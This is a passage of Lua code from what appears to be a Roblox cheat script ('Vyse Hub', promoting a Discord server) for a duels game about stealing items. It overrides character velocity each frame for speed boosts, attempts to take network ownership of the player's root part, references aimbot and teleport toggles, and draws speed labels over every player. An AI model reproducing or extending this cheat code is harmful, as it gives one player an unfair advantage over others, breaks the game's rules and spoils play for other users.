		return hum.PlatformStand or st == Enum.HumanoidStateType.Physics or st == Enum.HumanoidStateType.Ragdoll
	end

	-- Visible Hub MOVE_KEYS
	_L.MOVE_KEYS = _L.MOVE_KEYS or {
		[Enum.KeyCode.W] = true, [Enum.KeyCode.A] = true,
		[Enum.KeyCode.S] = true, [Enum.KeyCode.D] = true,
		[Enum.KeyCode.Up] = true, [Enum.KeyCode.Down] = true,
		[Enum.KeyCode.Left] = true, [Enum.KeyCode.Right] = true,
	}
	lastMoveDir = lastMoveDir or Vector3.zero

	-- Map VYSE mode flags -> Visible-style active speed
	local function getActiveMoveSpeed()
		-- V1 cycle: Normal / Carry / Lagger (and lagger+carry)
		local isLagger = (selectedMode == "Lagger" or laggerEnabled == true)
		local isCarry = (speedToggled == true) or (toggleStates["Carry Speed"] == true)
		if isLagger and isCarry then
			return tonumber(speedValues and speedValues.LaggerSteal) or tonumber(laggerSpeed) or 15
		elseif isLagger then
			return tonumber(speedValues and speedValues.LaggerBoost) or tonumber(laggerSpeed) or 15
		elseif isCarry then
			return tonumber(speedValues and speedValues.NormalSteal) or tonumber(carrySpeed) or 30
		else
			return tonumber(speedValues and speedValues.NormalBoost) or tonumber(normalSpeed) or 60
		end
	end

	local function getTargetSpeed(isStealing)
		-- keep steal auto-switch behavior, but resolve numbers through getActiveMoveSpeed when possible
		if shouldUseStealSpeed(isStealing) then
			return _L.getSelectedStealSpeed()
		end
		return getActiveMoveSpeed()
	end

	-- Visible Hub: applyASVelocitySpeed (exact movement write)
	local function applyASVelocitySpeed(dir, speed)
		local char = Player.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		local root = char and char:FindFirstChild("HumanoidRootPart")
		if not char or not hum or not root or hum.Health <= 0 then return end
		if _G._ZurichHub_MovementBlocked == true or _G._ExoticHub_MovementBlocked == true then
			root.AssemblyLinearVelocity = Vector3.new(0, math.min(root.AssemblyLinearVelocity.Y, 0), 0)
			return
		end
		if dir and dir.Magnitude > 0.05 then
			pcall(function() if root.SetNetworkOwner then root:SetNetworkOwner(Player) end end)
			local unit = dir.Unit
			root.AssemblyLinearVelocity = Vector3.new(unit.X * speed, root.AssemblyLinearVelocity.Y, unit.Z * speed)
			pcall(function() root.Velocity = Vector3.new(unit.X * speed, root.Velocity.Y, unit.Z * speed) end)
		else
			root.AssemblyLinearVelocity = Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
			pcall(function() root.Velocity = Vector3.new(0, root.Velocity.Y, 0) end)
		end
	end

	-- Visible Hub: applyVelocitySpeed (exact drive selection)
	local function applyVelocitySpeed()
		local char = Player.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		local root = char and char:FindFirstChild("HumanoidRootPart")
		if not char or not hum or not root or hum.Health <= 0 then return end
		if _G.dropActive or _G.IsDropping or _G.__ExoticSideRunActive then return end
		if toggleStates.Aimbot or toggleStates["Autoplay"] then
			return
		end
		pcall(function()
			if hum.CameraOffset and hum.CameraOffset.Magnitude > 0.05 then
				hum.CameraOffset = Vector3.new(0, 0, 0)
			end
		end)
		if isRagdollState(hum) and not _G._ExoticHitCountdownActive then
			lastMoveDir = Vector3.zero
			return
		end
		local spd = tonumber(getTargetSpeed(Player:GetAttribute("Stealing") == true)) or 16
		local md = hum.MoveDirection
		local dir = nil
		if md.Magnitude > 0.05 then
			lastMoveDir = md
			dir = md
		elseif lastMoveDir.Magnitude > 0.05 then
			local anyHeld = false
			for key in pairs(_L.MOVE_KEYS) do
				if UserInputService:IsKeyDown(key) then anyHeld = true break end
			end
			if anyHeld then dir = lastMoveDir end
		end
		if dir and dir.Magnitude > 0.05 then
			applyASVelocitySpeed(dir, spd)
		else
			applyASVelocitySpeed(nil, 0)
		end
	end

	local function stopSpeedBoost()
		if _G.__speedBoostConn then _G.__speedBoostConn:Disconnect(); _G.__speedBoostConn = nil end
		resetSpeedMovement()
	end

	local function startSpeedBoost()
		stopSpeedBoost()
		-- Visible Hub: RenderStepped velocity drive
		_G.__speedBoostConn = RunService.RenderStepped:Connect(function()
			if not toggleStates["Speed Boost"] then return end
			pcall(function() _L.updateAutoSpeedMethod(Player:GetAttribute("Stealing") == true) end)
			applyVelocitySpeed()
		end)
		if _G.__ExoticTrackConn then _G.__ExoticTrackConn(_G.__speedBoostConn) end
	end

	local function applySpeedBoostNow()
		if toggleStates.Aimbot or not toggleStates["Speed Boost"] then return end
		applyVelocitySpeed()
	end

	local function refreshSpeedBoost()
		if toggleStates["Speed Boost"] and not toggleStates.Aimbot then startSpeedBoost() else stopSpeedBoost() end
	end
	_G.__refreshSpeedBoost = refreshSpeedBoost
	_G.__stopSpeedBoost = stopSpeedBoost
	_G.__ExoticTrackStopper(function()
		toggleStates["Speed Boost"] = false
		stopSpeedBoost()
		_G.__ExoticResetSpeedDirection = nil
	end)
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(character)
		task.wait(0.5)
		resetSpeedMovement()
		if exoticRuntimeState.alive and Player.Character == character and toggleStates["Speed Boost"] and not toggleStates.Aimbot then startSpeedBoost() end
	end))
	_G.__ExoticTrackConn(Player.CharacterRemoving:Connect(function()
		stopSpeedBoost()
	end))
	-- Speed cycle V1 only
	FeatureToggles["Speed Boost"] = function()
		toggleStates["Speed Boost"] = not toggleStates["Speed Boost"]
		if toggleVisualUpdaters["Speed Boost"] then toggleVisualUpdaters["Speed Boost"]() end
		refreshSpeedBoost()
		saveConfig()
	end
	FeaturePostToggle["Speed Boost"] = function(active) if active then startSpeedBoost() else stopSpeedBoost() end end
	FeatureToggles["Carry Speed"] = function()
		toggleCarrySpeedMode()
	end
	FeaturePostToggle["Carry Speed"] = function(active)
		speedToggled = active
		setActivePairManualChoice(active)
		toggleStates["Speed Boost"] = true
		startSpeedBoost()
		applySpeedBoostNow()
		pcall(function() if _G.__refreshSpeedBillboards then _G.__refreshSpeedBillboards() end end)
	end
	FeatureToggles["Auto Carry Speed"] = function()
		toggleStates["Auto Carry Speed"] = not toggleStates["Auto Carry Speed"]
		local active = toggleStates["Auto Carry Speed"]
		local postToggle = FeaturePostToggle["Auto Carry Speed"]
		if postToggle then pcall(postToggle, active) end
		if toggleVisualUpdaters["Auto Carry Speed"] then pcall(toggleVisualUpdaters["Auto Carry Speed"]) end
		if saveConfig then pcall(saveConfig) end
	end
	local autoCarryStartedBoost = false
	FeaturePostToggle["Auto Carry Speed"] = function(active)
	if active and not toggleStates["Speed Boost"] then
	toggleStates["Speed Boost"] = true
	autoCarryStartedBoost = true
	startSpeedBoost()
	elseif not active and autoCarryStartedBoost then
	toggleStates["Speed Boost"] = false
	autoCarryStartedBoost = false
	stopSpeedBoost()
	end
	pcall(function() if _G.__refreshSpeedBillboards then _G.__refreshSpeedBillboards() end end)
	end
	-- Bubble Anti Lagger runs in Fall's local settings scope. It selects a
	-- movement preset; it does not change networking or toggle a lagging tool.
	do
		local connection, lastRoot, lastPos, lastVel
		local hits, lastTrigger = {}, -math.huge
		local function reset()
			lastRoot, lastPos, lastVel = nil, nil, nil
			lastTrigger = -math.huge
			table.clear(hits)
		end
		local function isHoldingBrainrot(char)
			if Player:GetAttribute("Stealing") == true or Player:GetAttribute("AntiKick") == true
				or char:GetAttribute("Stealing") == true or char:GetAttribute("Carrying") == true then return true end
			for _, obj in ipairs(char:GetChildren()) do
				local name = obj.Name:lower()
				if obj:IsA("Tool") then
					if name:find("brainrot") or name:find("skibidi") or name:find("toilet")
						or name:find("animal") or name:find("pet") then return true end
				elseif obj:IsA("Model") and obj:FindFirstChildWhichIsA("BasePart", true) then
					if name:find("brainrot") or name:find("animal") or name:find("carry")
						or name:find("grab") or name:find("steal") or name:find("hold") then return true end
				end
			end
			for _, key in ipairs({"Carrying", "IsCarrying", "Grabbed", "Holding", "StealHold", "HasGrab"}) do
				local value = char:FindFirstChild(key, true)
				if value and ((value:IsA("BoolValue") and value.Value) or (value:IsA("ObjectValue") and value.Value)
					or (value:IsA("StringValue") and value.Value ~= "")) then return true end
			end
			return false
		end
		local function isInDuelCountdown()
			local gui = Player:FindFirstChild("PlayerGui")
			local top = gui and gui:FindFirstChild("DuelsMachineTopFrame")
			local inner = top and top:FindFirstChild("DuelsMachineTopFrame")
			local timer = inner and inner:FindFirstChild("Timer")
			local label = timer and timer:FindFirstChild("Label")
			if not label or not label:IsA("TextLabel") then return false end
			local text = label.Text:upper():match("^%s*(.-)%s*$")
			if text == "GO" or text == "START" or text == "READY" then return true end
			local n = tonumber(text)
			return n ~= nil and n >= 0 and n <= 10
		end
		local function blocked()
			return toggleStates.Autoplay or toggleStates.Aimbot or toggleStates["Lagger Aimbot"]
				or toggleStates["TP Bat"] or toggleStates["Auto TP Down"] or toggleStates["Body Lock"]
				or toggleStates["Ragdoll TP"] or toggleStates["Auto Carry Enemy Base"]
				or _G.__ExoticSideRunActive or _G.__ExoticInstaResetBusy or _G.__ExoticDropActive
				or _G.dropActive or _G.IsDropping or _G._ExoticHub_MovementBlocked
		end
		local function applyLaggerMode(carry)
			-- Set the pair explicitly. toggleSpeedPair would invert carry on a second rollback.
			if selectedMode == "Lagger" and speedToggled == carry and toggleStates["Speed Boost"]
				and _G.__speedBoostConn and _G.__speedBoostConn.Connected then return end
			if toggleStates["Auto Carry Speed"] then
				laggerCarryManualOverride = false
				laggerCarrySelected = carry
			else
				_L.setManualCarryChoice("Lagger", carry)
			end
			selectMode("Lagger")
			laggerEnabled, speedToggled = true, carry
			toggleStates.Lagger, toggleStates["Carry Speed"], toggleStates["Speed Boost"] = true, carry, true
			_L.updateAutoSpeedMethod(carry)
			for _, name in ipairs({"Lagger", "Carry Speed", "Speed Boost"}) do
				if toggleVisualUpdaters[name] then pcall(toggleVisualUpdaters[name]) end
			end
			if _G.__refreshSpeedBillboards then pcall(_G.__refreshSpeedBillboards) end
			if _L.combatNotice then _L.combatNotice(carry and "Anti Lagger: Lagger Carry" or "Anti Lagger: Lagger Speed") end
			saveConfig()
		end
		local function sample(dt)
			if not toggleStates["Anti Lagger"] or not exoticRuntimeState.alive or blocked() then
				if lastRoot then reset() end
				return
			end
			local char = Player.Character
			local root = char and char:FindFirstChild("HumanoidRootPart")
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if not root or not hum or hum.Health <= 0 or root.Anchored or hum.Sit then
				if lastRoot then reset() end
				return
			end
			if lastRoot ~= root then reset(); lastRoot = root end
			local pos, previous, velocity = root.Position, lastPos, lastVel
			lastPos, lastVel = pos, _L.motionSample(root)
			if not previous or not dt or dt <= 0 then return end
			local delta = pos - previous
			local move = Vector3.new(delta.X, 0, delta.Z)
			local flat = Vector3.new(velocity.X, 0, velocity.Z)
			if move.Magnitude < 7 or flat.Magnitude < 10 or move:Dot(flat) >= 0 then return end
			local carry = isHoldingBrainrot(char)
			if not carry and isInDuelCountdown() then table.clear(hits); return end
			local now = os.clock()
			for index = #hits, 1, -1 do
				if now - hits[index] > 8 then table.remove(hits, index) end
			end
			table.insert(hits, now)
			if #hits >= 2 and now - lastTrigger >= 0.35 then
				table.clear(hits)
				lastTrigger = now
				applyLaggerMode(carry)
			end
		end
		local function stop()
			if connection then connection:Disconnect(); connection = nil end
			reset()
		end
		FeaturePostToggle["Anti Lagger"] = function(on)
			toggleStates["Anti Lagger"] = on == true
			if not on or not exoticRuntimeState.alive then stop(); return end
			if not connection then reset(); connection = RunService.Heartbeat:Connect(sample) end
		end
		local function setEnabled(on)
			if not exoticRuntimeState.alive then return end
			FeaturePostToggle["Anti Lagger"](on == true)
			if toggleVisualUpdaters["Anti Lagger"] then toggleVisualUpdaters["Anti Lagger"]() end
			saveConfig()
		end
		local api = {
			Start = function() setEnabled(true) end, Stop = function() setEnabled(false) end,
			SetEnabled = setEnabled, IsEnabled = function() return connection ~= nil end,
		}
		_G.__ExoticAntiLagger = api
		_G.__ExoticTrackStopper(function()
			stop()
			if _G.__ExoticAntiLagger == api then _G.__ExoticAntiLagger = nil end
		end)
		if toggleStates["Anti Lagger"] then
			FeaturePostToggle["Anti Lagger"](true)
			if selectedMode == "Lagger" and toggleStates["Speed Boost"] then refreshSpeedBoost() end
		end
	end
	-- End Bubble Anti Lagger.
	local sbSetupPending = {}
	local speedLabelCache = setmetatable({}, {__mode = "k"})
	local LOCAL_SPEED_GRADIENT_GUI1 = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(180, 220, 255)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 255, 255)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(180, 220, 255)),
	})
	local LOCAL_SPEED_GRADIENT_GUI2 = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(40, 110, 200)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(150, 200, 255)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(70, 150, 240)),
	})
	local OVERHEAD_TAG_TEXT = "WE LOVE VYSE DUELS | discord.gg/vysehubb"
	local OVERHEAD_FONT = (function()
		local ok, f = pcall(function() return Enum.Font.Fondamento end)
		return ok and f or Enum.Font.FredokaOne
	end)()
	local OVERHEAD_ORANGE = Color3.fromRGB(255, 140, 30)
	local function getOverheadAccentColor()
		if type(_G.__ExoticAccentColor) == "function" then
			local ok, c = pcall(_G.__ExoticAccentColor)
			if ok and typeof(c) == "Color3" then return c end
		end
		if typeof(_G.__ExoticCurtAccent) == "Color3" then return _G.__ExoticCurtAccent end
		local ct = tostring(_G["_ExoticHub_UI_ColorTheme"] or "purple")
		if _G.__ExoticHalloweenMode == true then return Color3.fromRGB(255, 126, 26) end
		if ct == "azure" then return Color3.fromRGB(56, 189, 248) end
		if ct == "green" then return Color3.fromRGB(52, 211, 153) end
		if ct == "blue" then return Color3.fromRGB(37, 99, 235) end
		if ct == "red" then return Color3.fromRGB(239, 68, 68) end
		if ct == "black" or ct == "bw" then return Color3.fromRGB(255, 255, 255) end
		if _G.__ExoticGuiTheme == "GUI 3" then return Color3.fromRGB(255, 45, 45) end
		if _G.__ExoticGuiTheme == "GUI 2" then return Color3.fromRGB(70, 150, 240) end
		return Color3.fromRGB(139, 92, 246)
	end
	local function getSpeedThemeGradient(isLocal)
		local accent = getOverheadAccentColor()
		return ColorSequence.new({
			ColorSequenceKeypoint.new(0, accent),
			ColorSequenceKeypoint.new(1, accent),
		})
	end
	local setupSpeedBillboard
	local function playExoticIntroSong() end
	local function getPlayerSpeedDisplayText(p)
	local char = p.Character
	local hrp = char and char:FindFirstChild("HumanoidRootPart")
	if not hrp then return p == Player and "0.0" or "0.0 spd" end
	local velocity = hrp.AssemblyLinearVelocity
	local realSpeed = Vector3.new(velocity.X, 0, velocity.Z).Magnitude
	if realSpeed < 0.05 then realSpeed = 0 end
	if p == Player then return string.format("%.1f", realSpeed) end
	return string.format("%.1f spd", realSpeed)
	end
	local function requestSpeedBillboard(char, isLocal)
	if not char or not char.Parent then return end
	if sbSetupPending[char] then return end
	sbSetupPending[char] = true
	task.spawn(function()
	setupSpeedBillboard(char, isLocal)
	sbSetupPending[char] = nil
	end)
	end
	setupSpeedBillboard = function(char, isLocal)
	task.wait(0.3)
	local head = char:FindFirstChild("Head")
	if not head then return end
	local old = head:FindFirstChild("GreenDuelsBB")
	if old then old:Destroy() end
	local oldExoticBill = head:FindFirstChild("ExoticSpeedBill")
	if oldExoticBill then oldExoticBill:Destroy() end
	local oldOverhead = head:FindFirstChild("ExoticHubOverhead")
	if oldOverhead then oldOverhead:Destroy() end
	for _, oldName in ipairs({"Green22sBB", "22sSpeedBill", "22sHubOverhead"}) do
		local stale = head:FindFirstChild(oldName)
		if stale then stale:Destroy() end
	end
	local torso = char:FindFirstChild("UpperTorso") or char:FindFirstChild("HumanoidRootPart")
	if torso then local oldTorsoBB = torso:FindFirstChild("GreenDuelsBB")
	if oldTorsoBB then oldTorsoBB:Destroy() end end
	local localPlayerGui = isLocal and Player:FindFirstChildOfClass("PlayerGui") or nil
	if localPlayerGui then
		local previousLocalBillboard = localPlayerGui:FindFirstChild("GreenDuelsBB")
		if previousLocalBillboard then previousLocalBillboard:Destroy() end
	end
	local bb = Instance.new("BillboardGui")
	bb.Adornee = head
	bb.Parent = localPlayerGui or head
	bb.Name = "GreenDuelsBB"
	bb:SetAttribute("ExoticThemeWorldAccent", true)
	bb.Size = isLocal and UDim2.fromOffset(160, 64) or UDim2.fromOffset(150, 48)
	bb.StudsOffset = isLocal and Vector3.new(0, 1.6, 0) or Vector3.new(0, 4.8, 0)
	bb.AlwaysOnTop = true
	bb.LightInfluence = 0
	bb.MaxDistance = 0
	local function applySpeedLabelStyle(lbl, localOnly)
	local customFont = nil
	pcall(function()
		if _G.ExoticFonts and _G.ExoticFonts.current then
			customFont = _G.ExoticFonts.current()
		end
	end)
	if customFont then
		pcall(function() lbl.FontFace = customFont end)
	else
		lbl.Font = OVERHEAD_FONT
	end
	local accent = getOverheadAccentColor()
	lbl.TextStrokeTransparency = 1
	lbl.TextColor3 = accent
	local stroke = Instance.new("UIStroke", lbl)
	stroke.Name = "SpeedThemeStroke"
	local h, s, v = accent:ToHSV()
	stroke.Color = Color3.fromHSV(h, math.min(s, 1), math.clamp(v * 0.22, 0.05, 0.35))
	stroke.Thickness = localOnly and 2.2 or 2.6
	stroke.Transparency = 0.15
	stroke.LineJoinMode = Enum.LineJoinMode.Round
	local grad = Instance.new("UIGradient")
	grad.Name = "SpeedTextGradient"
	grad.Rotation = 90
	grad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, accent),
		ColorSequenceKeypoint.new(1, accent),
	})
	grad.Parent = lbl
	end
	local discordLbl = Instance.new("TextLabel", bb)
	discordLbl.Name = "DiscordBillLbl"
	discordLbl.BackgroundTransparency = 1
	discordLbl.TextScaled = false
	discordLbl.TextStrokeTransparency = 1
	discordLbl.TextXAlignment = Enum.TextXAlignment.Center
	discordLbl.AnchorPoint = Vector2.new(0.5, 0)
	applySpeedLabelStyle(discordLbl, isLocal)
	if isLocal then
		bb.Size = UDim2.fromOffset(250, 116)
		bb.StudsOffset = Vector3.new(0, 2.9, 0)
		local titleImg = Instance.new("ImageLabel")
		titleImg.Name = "ExoticOverheadTitle"
		titleImg.BackgroundTransparency = 1
		titleImg.Size = UDim2.new(1, -4, 0, 34)
		titleImg.Position = UDim2.new(0.5, 0, 0, 0)
		titleImg.AnchorPoint = Vector2.new(0.5, 0)
		titleImg.ScaleType = Enum.ScaleType.Fit
		titleImg.ZIndex = 6
		titleImg.Parent = bb
		local activeColorTheme = tostring(_G["_ExoticHub_UI_ColorTheme"] or "purple"):lower()
		titleImg.Visible = not (activeColorTheme == "black" or activeColorTheme == "bw")
		pcall(function()
			local img = nil
			if type(_G.__ExoticGetThemeTitleImage) == "function" then img = _G.__ExoticGetThemeTitleImage() end
			if type(img) ~= "string" or img == "" then img = _G.__ExoticCurrentTitleImage end
			if type(img) ~= "string" or img == "" then img = _G.__ExoticCurtWordImage end
			if type(img) ~= "string" or img == "" then img = "rbxassetid://84426767564928" end
			titleImg.Image = img
			local tint = Color3.fromRGB(255, 255, 255)
			if type(_G.__ExoticGetThemeTitleTint) == "function" then
				local t = _G.__ExoticGetThemeTitleTint()
				if typeof(t) == "Color3" then tint = t end
			end
			titleImg.ImageColor3 = tint
		end)
		if titleImg.Visible then
			pcall(function() _G.__ExoticAttachBWTitleText(titleImg, 16) end)
		end
		discordLbl.Visible = true
		discordLbl.Text = "discord.gg/vysehubb"
		discordLbl.Size = UDim2.new(1, -6, 0, 44)
		discordLbl.Position = UDim2.new(0.5, 0, 0, 40)
		discordLbl.AnchorPoint = Vector2.new(0.5, 0)
		discordLbl.TextSize = 15
		discordLbl.Font = Enum.Font.FredokaOne
		discordLbl.ZIndex = 6
		do
			local a = getOverheadAccentColor()
			discordLbl.TextColor3 = a:Lerp(Color3.fromRGB(255, 255, 255), 0.55)
		end
		discordLbl.TextXAlignment = Enum.TextXAlignment.Center
	else
		discordLbl.Visible = false
		discordLbl.Text = ""
		discordLbl.Size = UDim2.new(1, 0, 0, 0)
	end
	local overheadDivider = Instance.new("Frame")
	overheadDivider.Name = "HalloweenDivider"
	overheadDivider.BorderSizePixel = 0
	overheadDivider.BackgroundColor3 = Color3.fromRGB(255, 126, 26)
	overheadDivider.BackgroundTransparency = 0.05
	overheadDivider.Size = UDim2.new(0.72, 0, 0, 1)
	overheadDivider.AnchorPoint = Vector2.new(0.5, 0)
	overheadDivider.Position = UDim2.new(0.5, 0, 0, isLocal and 28 or 22)
	overheadDivider.Visible = false
	overheadDivider.Parent = bb
	local dividerGlow = Instance.new("UIStroke")
	dividerGlow.Name = "HalloweenGlow"
	dividerGlow.Color = Color3.fromRGB(255, 126, 26)
	dividerGlow.Thickness = 2
	dividerGlow.Transparency = 0.15
	dividerGlow.Enabled = false
	dividerGlow.Parent = overheadDivider
	local speedLbl = Instance.new("TextLabel", bb)
	speedLbl.Name = "SpeedBillLbl"
	speedLbl.Size = UDim2.new(1, 0, 0, isLocal and 29 or 20)
	speedLbl.Position = UDim2.new(0, 0, 0, isLocal and 33 or 26)
	speedLbl.BackgroundTransparency = 1
	local owner = Players:GetPlayerFromCharacter(char)
	speedLbl.Text = owner and getPlayerSpeedDisplayText(owner) or "0.0"
	if owner then speedLabelCache[owner] = speedLbl end
	speedLbl.TextScaled = false
	speedLbl.TextSize = isLocal and 20 or 15
	applySpeedLabelStyle(speedLbl, isLocal)
	speedLbl.Font = Enum.Font.FredokaOne
	if isLocal then
		speedLbl.Visible = true
		speedLbl.TextTransparency = 0
		speedLbl.Position = UDim2.new(0.5, 0, 0, 74)
		speedLbl.AnchorPoint = Vector2.new(0.5, 0)
		speedLbl.Size = UDim2.new(1, -6, 0, 22)
		speedLbl.TextSize = 16
		speedLbl.ZIndex = 6
		speedLbl.TextXAlignment = Enum.TextXAlignment.Center
		speedLbl.Font = Enum.Font.FredokaOne
		do
			local a = getOverheadAccentColor()
			speedLbl.TextColor3 = a:Lerp(Color3.fromRGB(255, 255, 255), 0.55)
		end
		local g = speedLbl:FindFirstChild("SpeedTextGradient")
		if g then
			local a = getOverheadAccentColor()
			local light = a:Lerp(Color3.fromRGB(255, 255, 255), 0.55)
			g.Color = ColorSequence.new(light, light)
			g.Enabled = true
		end
		local live = owner and getPlayerSpeedDisplayText(owner) or "0.0"
		local cspd = math.floor(tonumber(carrySpeed) or tonumber(speedValues and speedValues.NormalSteal) or 29)
		speedLbl.Text = string.format("%.0f - NORMAL", tonumber(live) or 0)
	else
		speedLbl.Position = UDim2.new(0, 0, 0, 14)
		speedLbl.Size = UDim2.new(1, 0, 0, 20)
		speedLbl.TextSize = 15
	end
	pcall(function()
		if _G.ExoticFonts and _G.ExoticFonts.applyOne then
			local f = _G.ExoticFonts.current and _G.ExoticFonts.current() or nil
			_G.ExoticFonts.applyOne(discordLbl, f)
			_G.ExoticFonts.applyOne(speedLbl, f)
		end
	end)
	_G.__ExoticRegisterThemeRoot(bb)
	end
	local halloweenGlowTweens = setmetatable({}, {__mode = "k"})
	local function setHalloweenGlow(glow, enabled, thickness)
		if not glow then return end
		local existing = halloweenGlowTweens[glow]
		if enabled then
			glow.Enabled = true
			glow.Color = Color3.fromRGB(255, 126, 26)
			glow.Thickness = thickness or 2.5
			if not existing then
				local tween = game:GetService("TweenService"):Create(glow, TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true), {Transparency = 0.62, Thickness = 4})
				halloweenGlowTweens[glow] = tween
				tween:Play()
			end
		else
			if existing then pcall(function() existing:Cancel() end); halloweenGlowTweens[glow] = nil end
			glow.Transparency = 1
			glow.Thickness = 1
			glow.Enabled = false
		end
	end
	local function refreshHalloweenOverheadTheme()
		local halloween = false
		for _, p in ipairs(Players:GetPlayers()) do
			local char = p.Character
			local head = char and char:FindFirstChild("Head")
			local bb = nil
			if p == Player then
				local pg = Player:FindFirstChildOfClass("PlayerGui")
				bb = pg and pg:FindFirstChild("GreenDuelsBB")
			end
			bb = bb or (head and head:FindFirstChild("GreenDuelsBB"))
			if bb then
				local discord = bb:FindFirstChild("DiscordBillLbl")
				local speed = bb:FindFirstChild("SpeedBillLbl")
				local divider = bb:FindFirstChild("HalloweenDivider")
				if discord and p == Player then discord.Text = OVERHEAD_TAG_TEXT; discord.Visible = true; discord.TextStrokeTransparency = 1 end
				if speed then
					local base = getPlayerSpeedDisplayText(p)
					if halloween then
						local value = base:match("[Ss]peed:%s*(.-)%s*%-?%s*[Cc]arry$") or base:match("[Ss]peed:%s*(.*)$") or "0"
						speed.Text = "SPEED: " .. value .. " - CARRY"
					else speed.Text = base end
					local glow = speed:FindFirstChild("HalloweenGlow")
					if not glow then glow = Instance.new("UIStroke"); glow.Name = "HalloweenGlow"; glow.Parent = speed end
					setHalloweenGlow(glow, halloween, 2.5)
					local accent = getOverheadAccentColor()
					speed.TextColor3 = halloween and Color3.fromRGB(255, 157, 55) or accent
					local oldGrad = speed:FindFirstChild("SpeedTextGradient")
					if oldGrad then
						oldGrad.Enabled = not halloween
						if not halloween then oldGrad.Color = getSpeedThemeGradient(p == Player) end
					end
				end
				if discord then
					local accent = getOverheadAccentColor()
					discord.TextColor3 = halloween and Color3.fromRGB(255, 157, 55) or accent
					local glow = discord:FindFirstChild("HalloweenGlow")
					if not glow then glow = Instance.new("UIStroke"); glow.Name = "HalloweenGlow"; glow.Parent = discord end
					setHalloweenGlow(glow, halloween, 2.5)
					local grad = discord:FindFirstChild("SpeedTextGradient")
					if grad then
						grad.Enabled = not halloween
						if not halloween then grad.Color = getSpeedThemeGradient(p == Player) end
					end
				end
				if divider then
					divider.Visible = halloween
					local dg = divider:FindFirstChild("HalloweenGlow"); if dg then setHalloweenGlow(dg, halloween, 2) end
				end
			end
		end
	end
	_G.__ExoticRefreshHalloweenOverhead = refreshHalloweenOverheadTheme
	local function setupForPlayer(p)
	if p.Character then requestSpeedBillboard(p.Character, p == Player) end
	_G.__ExoticTrackConn(p.CharacterAdded:Connect(function(char) requestSpeedBillboard(char, p == Player) end))
	end
	for _, p in ipairs(Players:GetPlayers()) do
	if p ~= Player then setupForPlayer(p) end
	end
	_G.__ExoticTrackConn(Players.PlayerAdded:Connect(function(p) setupForPlayer(p) end))
	if Player.Character then requestSpeedBillboard(Player.Character, true) end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function(char)
	speedToggled = toggleStates["Carry Speed"] == true
	task.spawn(function()
	requestSpeedBillboard(char, true)
	pcall(function() if _G.__refreshSpeedBillboards then _G.__refreshSpeedBillboards() end end)
	end)
	end))
	local sbLastUpdate = 0
	local sbThrottle = 0.25
	local sbLastText = {}
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect((function(dt)
	sbLastUpdate = sbLastUpdate + (dt or 0)
	if sbLastUpdate < sbThrottle then return end
	sbLastUpdate = 0
	for _, p in ipairs(Players:GetPlayers()) do
	local char = p.Character
	if char then
	local sl = speedLabelCache[p]
	if not sl or not sl.Parent then
	speedLabelCache[p] = nil
	requestSpeedBillboard(char, p == Player)
	else
	local newText = getPlayerSpeedDisplayText(p)
	if p == Player then
		local cspd = math.floor(tonumber(carrySpeed) or tonumber(speedValues and speedValues.NormalSteal) or 29)
		newText = string.format("%.0f - NORMAL", tonumber(newText) or 0)
	end
	if sbLastText[p.UserId] ~= newText then
	sl.Text = newText
	sbLastText[p.UserId] = newText
	end
	end
	end
	end
	end)))
	_G.__refreshSpeedBillboards = function()
	for _, p in ipairs(Players:GetPlayers()) do
	local char = p.Character
	if not char then continue end
	local hrp = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso")
	local head = char:FindFirstChild("Head")
	local torso = char:FindFirstChild("UpperTorso") or hrp
	if not hrp and not head then continue end
	local localBillboard = nil
	if p == Player then
	local playerGui = Player:FindFirstChildOfClass("PlayerGui")
	localBillboard = playerGui and playerGui:FindFirstChild("GreenDuelsBB")
	end
	local bb = localBillboard or (head and (head:FindFirstChild("Green22sBB") or head:FindFirstChild("GreenDuelsBB")))
		or (torso and (torso:FindFirstChild("Green22sBB") or torso:FindFirstChild("GreenDuelsBB")))
	if not bb then continue end
	local sl = bb:FindFirstChild("SpeedBillLbl")
	local dl = bb:FindFirstChild("DiscordBillLbl")
	pcall(function()
		if _G.ExoticFonts and _G.ExoticFonts.applyOne then
			local f = _G.ExoticFonts.current and _G.ExoticFonts.current() or nil
			if sl then _G.ExoticFonts.applyOne(sl, f) end
			if dl then _G.ExoticFonts.applyOne(dl, f) end
		end
	end)
	if not sl then continue end
	speedLabelCache[p] = sl
	do
		local t = getPlayerSpeedDisplayText(p)
		if p == Player then
			local cspd = math.floor(tonumber(carrySpeed) or tonumber(speedValues and speedValues.NormalSteal) or 29)
			t = string.format("%.0f - NORMAL", tonumber(t) or 0)
		end
		sl.Text = t
	end
	if p == Player then
		local title = bb:FindFirstChild("ExoticOverheadTitle")
		if title and title:IsA("ImageLabel") then
			pcall(function()
				local img = _G.__ExoticGetThemeTitleImage and _G.__ExoticGetThemeTitleImage()
				if type(img) == "string" and img ~= "" then title.Image = img end
			end)
		end
		local light = getOverheadAccentColor():Lerp(Color3.fromRGB(255, 255, 255), 0.55)
		local dl = bb:FindFirstChild("DiscordBillLbl")
		if dl then
			dl.Text = "discord.gg/vysehubb"
			dl.TextColor3 = light
		end
		if sl then
			sl.TextColor3 = light
			local g = sl:FindFirstChild("SpeedTextGradient")
			if g then
				g.Color = ColorSequence.new(light, light)
				g.Enabled = true
			end
		end
	end
	do
	local accent = getOverheadAccentColor()
	local gradientColor = getSpeedThemeGradient(p == Player)
	local halloween = false
	local textCol = accent
	for _, child in ipairs(bb:GetChildren()) do
	if child:IsA("TextLabel") then
	child.TextColor3 = textCol
	local gradient = child:FindFirstChild("SpeedTextGradient")
	if gradient then
